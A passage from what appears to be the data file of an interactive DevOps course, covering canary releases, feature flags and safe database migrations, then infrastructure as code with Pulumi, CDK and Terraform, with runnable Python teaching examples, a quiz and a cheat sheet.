      c: ["key","lock_timeout in each migration. Indexes CONCURRENTLY. Fill up in portions, outside of the migration."], on: ["db"], o: {"mem":{"l":"Locks","c":["a report reads for 4 min, ALTER waits","all other queries wait behind the ALTER","the shop stands still"],"hl":[2]}},
      f: [["db","mem","good","all other queries wait behind the ALTER"]], note: "SET lock_timeout = '2s';   CREATE INDEX CONCURRENTLY ride_customer ON ride (customer);", m: ["a report reads for 4 min, ALTER waits","all other queries wait behind the ALTER","the shop stands still"] },
    { tag: "TRADE-OFF", n: "How much of it?", h: "What do you really need?", 
      p: ["For a small team with one service: a rolling update, a table with flags, `lock_timeout`, and a way back that has been practised. That is two days of work and prevents most of the bad evenings. A canary with automatic analysis pays with much traffic and several deployments a day; before that a flag at 5 % does almost the same, and needs no additional tool. Blue-green is for programs that start slowly or that must be tried out completely beforehand.",
          "Migrations run as a **Job before** the rollout, once, not at the start of each pod, or twenty pods would try it at the same time. And Friday afternoon? If deploying is small, automatic and quickly undone, the day does not matter. As long as it is not, do not deploy on Fridays. Look at four numbers from time to time: how often you deploy, how long a change takes to production, how many of them cause trouble, and how long it takes until this is over."],
      c: ["key","Begin with flags and a practised way back. Canary when there is enough traffic. Migrations once, before the rollout."], on: ["flag"], o: {"mem":{"l":"How much of it?","c":["20 requests per hour","a canary learns nothing","a flag for the team, then for all"],"hl":[2]}},
      f: [["flag","mem","good","a canary learns nothing"]], note: "deployment frequency · lead time · change failure rate · time to restore", m: ["20 requests per hour","a canary learns nothing","a flag for the team, then for all"] },
    { tag: "RECAP", n: "The next Friday", h: "What do you take along?", 
      p: ["Deploying and releasing are two things. The code goes out in small pieces, and a flag decides who sees it: stable per customer, asked once, with an owner and an end date. A canary compares the new version with the old one at the same time, after enough requests, by a business number too. The way back is one command and builds nothing. The database is changed in steps that fit both versions, with a lock timeout and in portions.",
          "The new price table is live now, for the second time. On Monday 5 % got it, after ten minutes the comparison stopped it: average price 2.40 instead of 3.10 €, in one town. Eleven rides. The cause was found on Tuesday morning, with coffee. In the evening it was at 20 %, on Thursday at 100. Then somebody asks a harmless question: \"Who actually created this cluster, and could we do it again?\" Silence. It was clicked together two years ago. That is the last lesson of this module."],
      c: ["key","Small, switchable, compared, reversible. Then the day of the week does not matter."], on: ["new"], o: {"mem":{"l":"The next Friday","c":["5 % for ten minutes","average price 2.40 instead of 3.10 €","11 rides instead of 2,900"],"hl":[2]}},
      f: [["new","mem","good","average price 2.40 instead of 3.10 €"]], note: "next: infrastructure as code", m: ["5 % for ten minutes","average price 2.40 instead of 3.10 €","11 rides instead of 2,900"] },
  ],
  code: { title: 'PYTHON', name: "canary.py", src: `from random import Random
from statistics import NormalDist

def worse(bad_new, n_new, bad_old, n_old):
    """Two proportions: how often would chance alone bring such a difference (one-sided)?"""
    p = (bad_new + bad_old) / (n_new + n_old)
    if p in (0, 1): return 1.0
    z = (bad_new / n_new - bad_old / n_old) / (p * (1 - p) * (1 / n_new + 1 / n_old)) ** 0.5
    return 1 - NormalDist().cdf(z)

p = 0.005
print(f"100 requests at 0.5 % errors: two or more by chance in {1 - (1 - p) ** 100 - 100 * p * (1 - p) ** 99:.0%} of the cases")
print(f"2 of 100 against 95 of 19,000: {worse(2, 100, 95, 19000):.3f} | 40 of 2000 against 190 of 38,000: {worse(40, 2000, 190, 38000):.6f}\\n")

def release(rate_new, rng, rate_old=0.005, per_minute=6000, minimum=2000, limit=0.01):
    """5 → 20 → 50 → 100 %. At each step wait for enough requests, then judge."""
    minutes, hit = 0, 0
    for weight in (5, 20, 50):
        n = [0, 0]; bad = [0, 0]
        while n[1] < minimum or minutes < 1:
            minutes += 1
            for _ in range(per_minute):
                new = rng.random() * 100 < weight
                n[new] += 1; bad[new] += rng.random() < (rate_new if new else rate_old)
        hit += bad[1]; chance = worse(bad[1], n[1], bad[0], n[0])
        print(f"  {weight:3} %: new {bad[1] / n[1]:.2%} old {bad[0] / n[0]:.2%} chance {chance:.3f}", end="")
        if chance < limit: print(f" → back to 0 after {minutes} min, {hit} customers with an error"); return
        print(" → go on")
    print(f"  100 % after {minutes} min")

for text, rate in [("as good as the old one", 0.005), ("every 33rd request fails", 0.03)]:
    print(text); release(rate, Random(7))`, out: `100 requests at 0.5 % errors: two or more by chance in 9% of the cases
2 of 100 against 95 of 19,000: 0.018 | 40 of 2000 against 190 of 38,000: 0.000000

as good as the old one
    5 %: new 0.62% old 0.49% chance 0.196 → go on
   20 %: new 0.45% old 0.47% chance 0.567 → go on
   50 %: new 0.46% old 0.54% chance 0.666 → go on
  100 % after 10 min
every 33rd request fails
    5 %: new 3.17% old 0.49% chance 0.000 → back to 0 after 7 min, 66 customers with an error
` },
  codes: [{ title: 'PYTHON', name: "flags.py", src: `import zlib
from dataclasses import dataclass
from datetime import date

@dataclass
class Flag:
    owner: str; until: date; percent: int = 0; always: frozenset = frozenset()

class Flags:
    def __init__(self, flags): self.flags = flags
    def on(self, name, customer):
        flag = self.flags.get(name)
        if flag is None: return False                              # unknown or service gone: the old behaviour
        return customer in flag.always or zlib.crc32(f"{name}:{customer}".encode()) % 100 < flag.percent
    def overdue(self, today): return [f"{n} ({f.owner})" for n, f in self.flags.items() if f.until < today]

flags = Flags({"new_prices": Flag("team-prices", date(2027, 1, 31), always=frozenset({"kim"})),
               "new_map": Flag("team-app", date(2026, 9, 30), percent=5)})
customers = [f"customer-{n}" for n in range(10_000)]
before = set()
for percent in (0, 5, 20, 100):
    flags.flags["new_prices"].percent = percent
    now = {c for c in customers if flags.on("new_prices", c)}
    print(f"{percent:3} %: {len(now):5} customers, kim: {flags.on('new_prices', 'kim')}, switched back: {len(before - now)}")
    before = now

flags.flags["new_prices"].percent = 5
prices = {c for c in customers if flags.on("new_prices", c)}; maps = {c for c in customers if flags.on("new_map", c)}
print("in both groups of 5 %:", len(prices & maps), "| if the name were missing in the hash:", len(maps))
print("unknown flag:", flags.on("typo", "kim"), "| overdue:", flags.overdue(date(2026, 12, 26)))`, out: `  0 %:     0 customers, kim: True, switched back: 0
  5 %:   479 customers, kim: True, switched back: 0
 20 %:  1963 customers, kim: True, switched back: 0
100 %: 10000 customers, kim: True, switched back: 0
in both groups of 5 %: 25 | if the name were missing in the hash: 472
unknown flag: False | overdue: ['new_map (team-app)']
` }, { title: 'PYTHON', name: "expand_contract.py", src: `import sqlite3

def v1_write(db, id, euro): db.execute("INSERT INTO ride (id, price) VALUES (?, ?)", (id, euro))
def v1_read(db, id): return db.execute("SELECT price FROM ride WHERE id = ?", (id,)).fetchone()[0]
def v2_write(db, id, euro): db.execute("INSERT INTO ride (id, price, price_cents) VALUES (?, ?, ?)", (id, euro, round(euro * 100)))      # writes both
v2_read = v1_read                                                                                                                     # reads the old one
def v3_read(db, id): return db.execute("SELECT price_cents FROM ride WHERE id = ?", (id,)).fetchone()[0] / 100                       # reads the new one
v3_write = v2_write
def v4_write(db, id, euro): db.execute("INSERT INTO ride (id, price_cents) VALUES (?, ?)", (id, round(euro * 100)))                  # has forgotten the old one
v4_read = v3_read

def together(db, *versions, start):
    """Both versions of a rolling update write, and each reads what the other has written."""
    for i, (write, _) in enumerate(versions): write(db, start + i, 3.1)
    for _, read in versions:
        for i in range(len(versions)):
            if read(db, start + i) != 3.1: return "wrong"
    return "ok"

def attempt(f, *args, **kw):
    try: return f(*args, **kw)
    except (sqlite3.OperationalError, sqlite3.IntegrityError, TypeError) as e: return f"{type(e).__name__}: {e}"

def new_db():
    db = sqlite3.connect(":memory:"); db.execute("CREATE TABLE ride (id INTEGER PRIMARY KEY, price REAL)")
    for n in range(2500): v1_write(db, n, 3.1)
    return db

V1, V2, V3, V4 = (v1_write, v1_read), (v2_write, v2_read), (v3_write, v3_read), (v4_write, v4_read)
db = new_db(); db.execute("ALTER TABLE ride RENAME price TO price_cents")
print("rename at once, old pods still run:", attempt(together, db, V1, V4, start=9000))

db = new_db()
print("\\n1. expand"); db.execute("ALTER TABLE ride ADD COLUMN price_cents INTEGER"); print("   v1 and v2 together:", attempt(together, db, V1, V2, start=9000))
print("2. too early: v3 reads the new column:", attempt(v3_read, db, 5))
portions = 0
while db.execute("UPDATE ride SET price_cents = round(price * 100) WHERE id IN (SELECT id FROM ride WHERE price_cents IS NULL LIMIT 1000)").rowcount:
    db.commit(); portions += 1                                     # short locks, can be interrupted at any time
print(f"3. filled up in {portions} portions")
print("4. v2 and v3 together:", attempt(together, db, V2, V3, start=9100))
print("5. v3 and v4 together:", attempt(together, db, V3, V4, start=9200))
db.execute("ALTER TABLE ride DROP COLUMN price")
print("6. contract, only v4 runs:", attempt(together, db, V4, V4, start=9300), "| the way back to v3 is closed:", attempt(v3_write, db, 9400, 3.1))`, out: `rename at once, old pods still run: OperationalError: table ride has no column named price

1. expand
   v1 and v2 together: ok
2. too early: v3 reads the new column: TypeError: unsupported operand type(s) for /: 'NoneType' and 'int'
3. filled up in 3 portions
4. v2 and v3 together: ok
5. v3 and v4 together: ok
6. contract, only v4 runs: ok | the way back to v3 is closed: OperationalError: table ride has no column named price
` }, { title: 'PYTHON', name: "rollout.yaml", norun: true, src: `# ---- Argo Rollouts: a canary that judges itself ----
apiVersion: argoproj.io/v1alpha1
kind: Rollout
metadata: {name: rides}
spec:
  strategy:
    canary:
      steps:
        - setWeight: 5
        - pause: {duration: 10m}
        - analysis: {templates: [{templateName: compare}]}         # worse than the stable version → back to 0
        - setWeight: 20
        - pause: {duration: 10m}
        - analysis: {templates: [{templateName: compare}]}
        - setWeight: 50
        - pause: {duration: 10m}
---
apiVersion: argoproj.io/v1alpha1
kind: AnalysisTemplate
metadata: {name: compare}
spec:
  metrics:
    - name: average-price                                          # a number of the business, new compared with old
      failureCondition: result[0] < 0.9 || result[0] > 1.1
      provider: {prometheus: {address: "http://prometheus:9090", query: "sum(rate(ride_price_sum{track='canary'}[10m])) / sum(rate(ride_price_count{track='canary'}[10m])) / (sum(rate(ride_price_sum{track='stable'}[10m])) / sum(rate(ride_price_count{track='stable'}[10m])))"}}
---
# ---- Alembic: a migration that disturbs nobody ----
# def upgrade():
#     op.execute("SET lock_timeout = '2s'")
#     op.add_column("ride", sa.Column("price_cents", sa.Integer, nullable=True))
#     with op.get_context().autocommit_block():                    # CONCURRENTLY does not work in a transaction
#         op.create_index("ride_customer", "ride", ["customer"], postgresql_concurrently=True)` }],
  quiz: [["Which value decides whether a customer sees the new function at 5 %?",["random() < 0.05","A stable hash of flag and customer","The time of day"],1,"Otherwise the same customer sees now the one and now the other."],["You want to rename a column while a rolling update is going on. What do you do?",["First the migration, then the pods","First the pods, then the migration","Add the new column, write both, fill up, read the new one, delete the old one later"],2,"No order fits a direct renaming, because both versions run at the same time."],["The canary has 2 errors in 100 requests, the old version 0.5 %. What do you do?",["Wait for more requests","Go back at once","Go to 100 %"],0,"By chance this happens in 9 % of all cases."]],
  cheat: ["Deploying ≠ releasing. Code goes out switched off, a flag releases it.","Rolling (default), blue-green (quickest way back), canary (small part, compared), recreate (gap, never two versions).","Canary: same time, minimum number of requests, technical **and** business numbers, automatic way back.","Flag: `crc32(f\"{flag}:{customer}\") % 100 < percent`, asked once per request, default = old, owner and end date.","Way back: one practised command, no new build. First back, then search.","Database: expand → write both → fill up → read new → contract. Every step fits N and N−1.","Migration: `SET lock_timeout = '2s'`, `CREATE INDEX CONCURRENTLY`, portions of 1,000, run once as a Job.","Four numbers: how often, how long to production, share with trouble, time to recover."],
}),
/* == end release-strategies-python == */
/* == iac-pulumi == */
'iac-pulumi': lesson({
  min: 35,
  learn: ["Explain what infrastructure as code is good for","Read and write a small Pulumi program","Understand outputs, state and the plan","Recognise drift and dangerous replacements","Compare Pulumi, CDK and Terraform","Test infrastructure and roll it out by a pipeline"],
  met: ["Input", "Operation", "Result"],
  boxes: [["prog","The program","doc","what you want"],["plan","The plan","search","what would change"],["state","The state","layers","what is known"],["cloud","The cloud","server","what is there"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Nobody knows", h: "Could you build it again?", 
      p: ["The bike rental company wants to open in a second country, with the same systems in a region there. \"Just as here,\" says the boss. Only, what *is* here? The cluster was clicked together in a web console two years ago. There is a database with 14 settings, three buckets, one of which nobody knows, and a firewall rule with the comment \"temporary\". Whoever did it has left. Copying it by hand takes two weeks, and it becomes similar, but not the same.",
          "**Infrastructure as code** means: all of this stands in files in the repository. A tool reads them, compares them with what there is in the cloud, and creates, changes or deletes the difference. You know the idea from Kubernetes: wanted state, actual state, one step after another. So the second country becomes a second set of settings. And every change goes the way that code goes: a branch, a plan that everybody can read, a second pair of eyes, a pipeline."],
      c: ["key","What was clicked together, nobody can repeat. What stands in files can be read, checked and built again."], on: ["cloud"], o: {"mem":{"l":"Nobody knows","c":["\"just as here\", clicked by hand","2 weeks, similar but not the same","with code: a second set of settings"],"hl":[2]}},
      f: [["cloud","mem","good","2 weeks, similar but not the same"]], note: "pulumi up --stack norway", m: ["\"just as here\", clicked by hand","2 weeks, similar but not the same","with code: a second set of settings"], hub: [["java","terraform"]] },
    { tag: "CONCEPT", n: "A program", h: "What does Pulumi look like?", 
      p: ["**Pulumi** lets you describe the infrastructure in ordinary Python. `aws.s3.Bucket(\"invoices\", …)` does not create a bucket at once. It *registers* the wish. When the program has run to its end, the Pulumi engine knows all the wishes, compares them with the state, and shows a plan. Only when you agree does it call the cloud. So the program describes what should be there **at the end**, and not the steps to get there. Run it twice, and the second time nothing happens.",
          "Because it is Python, everything you know works: a `for` over three regions, a function that creates a bucket with the right settings, types that your editor completes, tests with pytest, packages with uv. `Pulumi.yaml` describes the project, and for each environment there is a **stack** with its own file, `Pulumi.norway.yaml`, for example with the size of the database. `pulumi preview` shows the plan, `pulumi up` carries it out, `pulumi destroy` clears everything away."],
      c: ["key","The program registers wishes. The engine compares, plans, and then carries it out. Twice is as good as once."], on: ["prog"], o: {"mem":{"l":"A program","c":["Bucket(\"invoices\") in the program, already in the cloud","pulumi up","\"1 unchanged\", nothing happens"],"hl":[2]}},
      f: [["prog","mem","good","pulumi up"]], note: "bucket = aws.s3.Bucket(\"invoices\", tags={\"team\": \"billing\"})", m: ["Bucket(\"invoices\") in the program, already in the cloud","pulumi up","\"1 unchanged\", nothing happens"] },
    { tag: "THEORY", n: "Values of the future", h: "Why is bucket.arn not a text?", 
      p: ["The address of the database is known only when it exists. In the program, though, you need it at once, for the settings of the service. So Pulumi gives you an `Output[str]`: a promise, similar to a *future*. You cannot print it or put it together with `+`. With `db.address.apply(lambda a: f\"postgresql://{a}/rides\")` you say what is to happen with it when it is there, and get a new output. For several at once there are `Output.all(…)` and `Output.format(…)`.",
          "The second benefit is the order. If the output of the database goes into the service, Pulumi knows that the service depends on it: create the database first, delete the service first, and everything that is independent at the same time. You do not have to say `depends_on`, except where the connection is not visible in the values. The most frequent mistake is `f\"{db.address}\"`: that puts the *description* of the promise into the text. Pulumi writes a warning into it, but nobody reads that at midnight."],
      c: ["key","Output = a value that comes later. apply, format, all. The dependencies follow from it by themselves."], on: ["prog"], o: {"mem":{"l":"Values of the future","c":["f\"postgresql://{db.address}/rides\"","the output is not a text yet","\"…Calling __str__ on an Output[T] is not supported…\" in the address"],"hl":[2]}},
      f: [["prog","mem","good","the output is not a text yet"]], note: "url = pulumi.Output.format(\"postgresql://{0}/rides\", db.address)", m: ["f\"postgresql://{db.address}/rides\"","the output is not a text yet","\"…Calling __str__ on an Output[T] is not supported…\" in the address"] },
    { tag: "THEORY", n: "The state", h: "How does the tool know what belongs to it?", 
      p: ["Between your program and the cloud lies a third thing, the **state**: a file which says that \"invoices\" in the program is the bucket `invoices-7f3a` in the cloud, with these settings at the last run. Without it the tool would not know whether a bucket in the account is an old one of its own or belongs to somebody else. If you delete a resource from the program, it stands only in the state, and precisely from this Pulumi sees that it has to be removed.",
          "So the state is valuable. It never lies on a laptop but in a common place: Pulumi Cloud, or a bucket with versions. During a change it is **locked**, so that not two people change things at the same time. And it contains passwords: Pulumi encrypts values marked as secret, in Terraform they stand in it as plain text, while OpenTofu can encrypt the whole file. If a run breaks off in the middle, `pulumi refresh` reads from the cloud what is really there."],
      c: ["key","State = which wish belongs to which real thing. In a common place, locked, protected like a password."], on: ["state"], o: {"mem":{"l":"The state","c":["state only on Kim's laptop, Kim is on holiday","the tool knows nothing","it wants to create everything a second time"],"hl":[2]}},
      f: [["state","mem","good","the tool knows nothing"]], note: "pulumi login s3://rides-state   ·   pulumi refresh", m: ["state only on Kim's laptop, Kim is on holiday","the tool knows nothing","it wants to create everything a second time"] },
    { tag: "CONCEPT", n: "The plan", h: "What does the preview tell you?", 
      p: ["Four signs. `+` create, `~` change in place, `-` delete, and `+-` **replace**: some properties cannot be changed afterwards, for example the name of a database or its zone. Then a new one is created and the old one deleted, together with its content. In a plan of 40 lines this is a small sign beside the word `aws:rds:Instance`. Whoever overlooks it has an empty database. So read a plan from the dangerous end: first all `-` and `+-`, then the rest.",
          "Protect what holds data. `protect=True` refuses each deletion until somebody removes it with intent, and the cloud has a protection of its own, `deletion_protection`. The other trap is **renaming in the program**: if the variable or the name \"invoices\" becomes \"bills\", the old wish disappears and a new one appears, so delete and create. With `aliases` you say that it is the same thing. In the pipeline a rule may demand a second approval for every plan with a replacement."],
      c: ["key","Read replace and delete first. protect for everything with data. Renaming = delete + create, except with aliases."], on: ["plan"], o: {"mem":{"l":"The plan","c":["engine_version unchanged, name \"rides\" → \"rides-prod\"","+- replace","a new, empty database"],"hl":[2]}},
      f: [["plan","mem","good","+- replace"]], note: "ResourceOptions(protect=True, aliases=[Alias(name=\"invoices\")])", m: ["engine_version unchanged, name \"rides\" → \"rides-prod\"","+- replace","a new, empty database"] },
    { tag: "PROBLEM", n: "Drift", h: "What if somebody clicks all the same?", 
      p: ["On Sunday night the database is full. Somebody opens the console and doubles the disk, quite rightly. On Tuesday another person changes a tag in the code, and in the plan stands `~ storage: 200 → 100`. Reality and code have moved apart, this is called **drift**. If nobody reads the plan, the emergency repair is undone, or fails, for a disk cannot shrink.",
          "Drift cannot be forbidden, but it can be seen. A nightly run with `pulumi preview --refresh --expect-no-changes` reports it by its exit code. Then the change is either taken over into the code or reversed. Three habits help: after each incident \"is it in the code?\" belongs to the list; in production people have only reading rights in the console, with an emergency access that rings a bell; and what is deliberately changed by others, such as the number of pods by the autoscaler, is excluded with `ignore_changes`."],
      c: ["warn","Changed by hand and not in the code: the next run turns it back."], bad: ["cloud"], o: {"mem":{"l":"Drift","c":["disk doubled in the console, code says 100","next pulumi up","storage: 200 → 100"],"hl":[2]}},
      f: [["cloud","mem","bad","next pulumi up"]], note: "pulumi preview --refresh --expect-no-changes   # every night", m: ["disk doubled in the console, code says 100","next pulumi up","storage: 200 → 100"] },
    { tag: "SOLUTION", n: "What is there already", h: "How do you get two years of clicks into files?", 
      p: ["Nobody begins on an empty field. `pulumi import aws:s3/bucket:Bucket invoices rides-invoices` reads an existing bucket, writes it into the state, and prints the Python code for it. The thing itself remains untouched. Then you run the preview, and it must say **unchanged**. If it does not, your program describes something else than what is there; change the program until the plan is empty. Only then comes the next one. This is slow and boring, and exactly right.",
          "Begin with something harmless, such as a queue, and take the database last. It gets `protect=True` in the same commit. What nobody can explain is worth a question of its own: who uses it, what does it cost, may it go? Do not improve anything while you import, not even the ugly name, for otherwise you never know whether the difference comes from you or was there before. When a part is finished, take away the writing rights in the console for it, or it grows a second time."],
      c: ["key","Import, preview, adapt until nothing changes, then the next one. Improve only afterwards."], on: ["state"], o: {"mem":{"l":"What is there already","c":["bucket clicked in 2024","pulumi import","the plan says \"unchanged\", from now on it belongs to the code"],"hl":[2]}},
      f: [["state","mem","good","pulumi import"]], note: "pulumi import aws:s3/bucket:Bucket invoices rides-invoices", m: ["bucket clicked in 2024","pulumi import","the plan says \"unchanged\", from now on it belongs to the code"] },
    { tag: "CONCEPT", n: "CDK", h: "What does Amazon's way look like?", 
      p: ["The **AWS CDK** is Python too, but works differently. Your program runs and produces a large JSON file, a *CloudFormation* template; this is called `synth`. After that AWS itself takes over: it keeps the state, carries out the changes, and turns back when something fails. You have no state file to look after. The price: only AWS, and the errors come from CloudFormation, far from your line of Python. Node.js must be installed too, for behind the Python there is TypeScript.",
          "Its strength are the **constructs** in three levels. `CfnBucket` is one-to-one what CloudFormation knows. `s3.Bucket` has sensible defaults and methods: `bucket.grant_read(function)` writes the access rule with exactly the rights needed. And `ApplicationLoadBalancedFargateService` puts up a whole service with load balancer in ten lines. That is comfortable, as long as you know what comes out of it; so look at `cdk diff` and at the template from time to time."],
      c: ["key","CDK → CloudFormation template → AWS carries it out and keeps the state. Only for AWS."], on: ["prog"], o: {"mem":{"l":"CDK","c":["bucket.grant_read(fn)","synth","25 lines of JSON with exactly the rights needed"],"hl":[2]}},
      f: [["prog","mem","good","synth"]], note: "cdk synth · cdk diff · cdk deploy", m: ["bucket.grant_read(fn)","synth","25 lines of JSON with exactly the rights needed"] },
    { tag: "CONCEPT", n: "Terraform", h: "What do most teams use?", 
      p: ["**Terraform** has a language of its own, HCL. It is not a programming language but a description with a few loops and functions: a `resource` block for each thing. That sounds like a disadvantage, but it has a reason: everybody can read it, also people who do not program, and there is not much room for cleverness. The model is the same as with Pulumi: state, `plan`, `apply`. The providers for AWS, Cloudflare, GitHub and thousands of others come from this world; Pulumi uses many of them as well.",
          "In 2023 the licence changed, and since then there has been **OpenTofu**, a free branch under the Linux Foundation, which has gone its own way, among other things with an encrypted state. For most files both work. The *CDK for Terraform*, which generated Terraform from Python, was **ended** by HashiCorp in December 2025 and the repository archived; a community carries on a branch, but do not begin anything new with it. If you see it in an old project: `cdktf synth --hcl` writes ordinary HCL."],
      c: ["key","HCL: less power, more readable, the widest spread. OpenTofu is the free branch. CDKTF is finished."], on: ["prog"], o: {"mem":{"l":"Terraform","c":["old project with cdktf","archived since December 2025","cdktf synth --hcl, then on with HCL"],"hl":[2]}},
      f: [["prog","mem","good","archived since December 2025"]], note: "resource \"aws_s3_bucket\" \"invoices\" { bucket = \"rides-invoices\" }", m: ["old project with cdktf","archived since December 2025","cdktf synth --hcl, then on with HCL"] },
    { tag: "TRADE-OFF", n: "Which one?", h: "Python or a language of its own?", 
      p: ["For Python speaks: one language in the team, real functions and tests, types in the editor, loops without tricks. Against it: a program can do **everything**. Somebody reads a file, asks the time or a database, and the plan is different every time. An `if` in a loop in a class, and nobody sees any more in the review what comes out. So write infrastructure code *boringly*: no input except the settings, no time, no chance, flat rather than clever. And judge the plan, not the program.",
          "A rule of thumb. If your company already uses Terraform, use it too; the common way is worth more than your favourite language. If you are a Python team that builds its own platform with a lot of logic, Pulumi. If you have only AWS and want to be quick, CDK. And if you have one server and a database, three commands in a README and a script are enough for the beginning. It becomes important when a second person changes things, or when a second environment appears."],
      c: ["key","What the company uses, wins. Infrastructure code should be boring: the same input, the same plan."], on: ["plan"], o: {"mem":{"l":"Which one?","c":["if datetime.now().hour < 8: size = \"small\"","plan in the morning ≠ plan at noon","nobody can check it"],"hl":[2]}},
      f: [["plan","mem","good","plan in the morning ≠ plan at noon"]], note: "same program + same settings = same plan", m: ["if datetime.now().hour < 8: size = \"small\"","plan in the morning ≠ plan at noon","nobody can check it"] },
    { tag: "SOLUTION", n: "Parts and tests", h: "How do you avoid copying everything?", 
      p: ["If each team creates its buckets itself, one of them is public some day. Put your rules into a part of your own: a `ComponentResource` called `SafeBucket`, which is encrypted, private and has versions, and asks only for a name and a team. Then nobody has to know the twelve settings. Shared as a package in your registry, with a version, it is the same as any library. Keep the parts small: a component with 40 parameters is only a detour.",
          "Tests exist on three levels. **Unit tests**: `pulumi.runtime.set_mocks` replaces the cloud; pytest checks in milliseconds that each bucket has a tag and none is public. **Rules** (*policy as code*, with Pulumi or with Open Policy Agent) look at each plan, no matter who has written the program: \"no database without protection\". And an **integration test** really creates a small stack, tries it out and destroys it; expensive, so at night. For most teams the first two are enough."],
      c: ["key","Good defaults in parts of your own, rules on the plan. The cloud is replaced in unit tests."], on: ["prog"], o: {"mem":{"l":"Parts and tests","c":["SafeBucket(\"invoices\", team=\"billing\")","encrypted, private, versions, tag","nobody has to think of it"],"hl":[2]}},
      f: [["prog","mem","good","encrypted, private, versions, tag"]], note: "class SafeBucket(pulumi.ComponentResource): …", m: ["SafeBucket(\"invoices\", team=\"billing\")","encrypted, private, versions, tag","nobody has to think of it"] },
    { tag: "PROBLEM", n: "How large?", h: "What does a mistake take down with it?", 
      p: ["Everything in one stack: network, cluster, database, 40 services. A plan takes nine minutes, two people always wait for the lock, and a mistake in the name of a queue stands in the same plan as the database. So divide by **how often it changes and how bad a loss is**: the network once a year, the database seldom and very carefully, the services daily. The upper ones read what they need from the outputs of the lower ones, `StackReference`. For each environment one stack, in separate accounts.",
          "Nobody runs `pulumi up` from a laptop. In the pull request the pipeline runs the preview, and writes the plan as a comment; after the merge it carries it out, with an approval for production. It signs in by OIDC, as in the first lesson. Secrets are set with `pulumi config set --secret` and lie encrypted in the file, or better come from the secret store at run time. And give the pipeline only the rights that this stack needs, for with \"administrator\" a mistake in the code is a mistake in the whole account."],
      c: ["warn","One stack for everything = every small change can hit the database."], bad: ["state"], o: {"mem":{"l":"How large?","c":["40 services + database in one stack","a wrong queue name","the plan also contains +- database"],"hl":[2]}},
      f: [["state","mem","bad","a wrong queue name"]], note: "stacks: network · data · platform · one per service", m: ["40 services + database in one stack","a wrong queue name","the plan also contains +- database"] },
    { tag: "RECAP", n: "The second country", h: "What do you take along?", 
      p: ["You describe the end, not the way. The engine compares program, state and cloud, and shows a plan, of which you read deleting and replacing first. Values that come later are outputs, and give the order. The state is common, locked and protected. What was clicked shows up as drift. Pulumi and CDK are Python, Terraform and OpenTofu have their own language; the company decides, not taste. Small stacks, good defaults, rules on the plan, all through the pipeline.",
          "The bike rental company needed three weeks to import what was there, `pulumi import` helped. In doing so somebody found the bucket which nobody knew: old customer data that should long have been deleted. After that Norway took a day and a half. With this the whole way is in the repository: the code, its tests, the image, the release and the ground it all stands on. Whoever starts here tomorrow clones it, reads, and can build everything again. That is the real goal of this part of the course."],
      c: ["key","Wanted state in files, a plan that is read, a pipeline that carries it out. Then everything can be built again."], on: ["plan"], o: {"mem":{"l":"The second country","c":["new region by hand: 2 weeks, similar","with code","a day and a half, the same"],"hl":[2]}},
      f: [["plan","mem","good","with code"]], note: "code · tests · image · release · infrastructure: one repository, one way", m: ["new region by hand: 2 weeks, similar","with code","a day and a half, the same"] },
  ],
  code: { title: 'PYTHON', name: "engine.py", src: `from graphlib import TopologicalSorter

REPLACE = {"name", "zone"}                                         # cannot be changed afterwards

def plan(program, state):
    """The heart of Pulumi and Terraform: compare wishes with the state. program: name → (type, inputs, needs)."""
    order = list(TopologicalSorter({n: needs for n, (_, _, needs) in program.items()}).static_order())
    steps = []
    for name in order:
        kind, inputs, needs = program[name]
        if name not in state: steps.append(("+ ", name, "create")); continue
        old = state[name]["inputs"]
        changed = {k: (old.get(k), inputs.get(k)) for k in old.keys() | inputs.keys() if old.get(k) != inputs.get(k)}
        if changed:
            sign = "+-" if changed.keys() & REPLACE else "~ "
            steps.append((sign, name, ", ".join(f"{k}: {a} → {b}" for k, (a, b) in sorted(changed.items()))))
    gone = [n for n in state if n not in program]
    reverse = TopologicalSorter({n: [m for m in state[n]["needs"] if m in gone] for n in gone}).static_order()
    return steps + [("- ", n, "delete") for n in reversed(list(reverse))]

def up(program, state, cloud, protect=()):
    for sign, name, _ in plan(program, state):
        if sign in ("- ", "+-") and name in protect: raise PermissionError(f"{name} is protected")
        if sign == "- ": del state[name], cloud[name]; continue
        if sign == "+-": cloud[name] = {"rows": 0}
        kind, inputs, needs = program[name]
        cloud[name] = cloud.get(name, {"rows": 0}) | inputs
        state[name] = {"inputs": dict(inputs), "needs": list(needs)}

def show(title, steps): print(title, *(f"\\n   {s} {n:9} {t}" for s, n, t in steps) if steps else ["nothing to do"])

program = {"service": ("Service", {"image": "4f2a"}, ["db", "bucket"]), "db": ("Database", {"name": "rides", "disk": 100}, ["network"]),
           "bucket": ("Bucket", {"private": True}, []), "network": ("Network", {"range": "10.0.0.0/16"}, [])}
state, cloud = {}, {}
show("first run", plan(program, state)); up(program, state, cloud); cloud["db"]["rows"] = 2_000_000
show("once more:", plan(program, state))

cloud["db"]["disk"] = 200                                          # Sunday night, by hand in the console
show("drift, without refresh:", plan(program, state))
state["db"]["inputs"]["disk"] = cloud["db"]["disk"]                # refresh: read the reality
show("drift, with refresh:", plan(program, state))
program["db"][1]["disk"] = 200                                     # taken over into the code

program["db"][1]["name"] = "rides-prod"
show("renamed", plan(program, state))
try: up(program, state, cloud, protect={"db"})
except PermissionError as e: print("with protect:   ", e, "| rows:", cloud["db"]["rows"])
up(program, state, cloud); print("without protect: rows:", cloud["db"]["rows"])
del program["service"], program["bucket"]
show("no longer in the program", plan(program, state))`, out: `first run 
   +  bucket    create 
   +  network   create 
   +  db        create 
   +  service   create
once more: nothing to do
drift, without refresh: nothing to do
drift, with refresh: 
   ~  db        disk: 200 → 100
renamed 
   +- db        name: rides → rides-prod
with protect:    db is protected | rows: 2000000
without protect: rows: 0
no longer in the program 
   -  service   delete 
   -  bucket    delete
` },
  codes: [{ title: 'PYTHON', name: "outputs.py", src: `class Output:
    """A value that comes later. Knows from which resources it comes, and so gives the order."""
    def __init__(self, compute, needs): self.compute, self.needs = compute, frozenset(needs)
    def apply(self, f): return Output(lambda: f(self.compute()), self.needs)
    def __str__(self): return "<Output: use apply or format>"
    @staticmethod
    def all(*values):
        values = [v if isinstance(v, Output) else Output(lambda v=v: v, ()) for v in values]
        return Output(lambda: [v.compute() for v in values], frozenset().union(*(v.needs for v in values)))
    @staticmethod
    def format(text, *values): return Output.all(*values).apply(lambda vs: text.format(*vs))

class Stack:
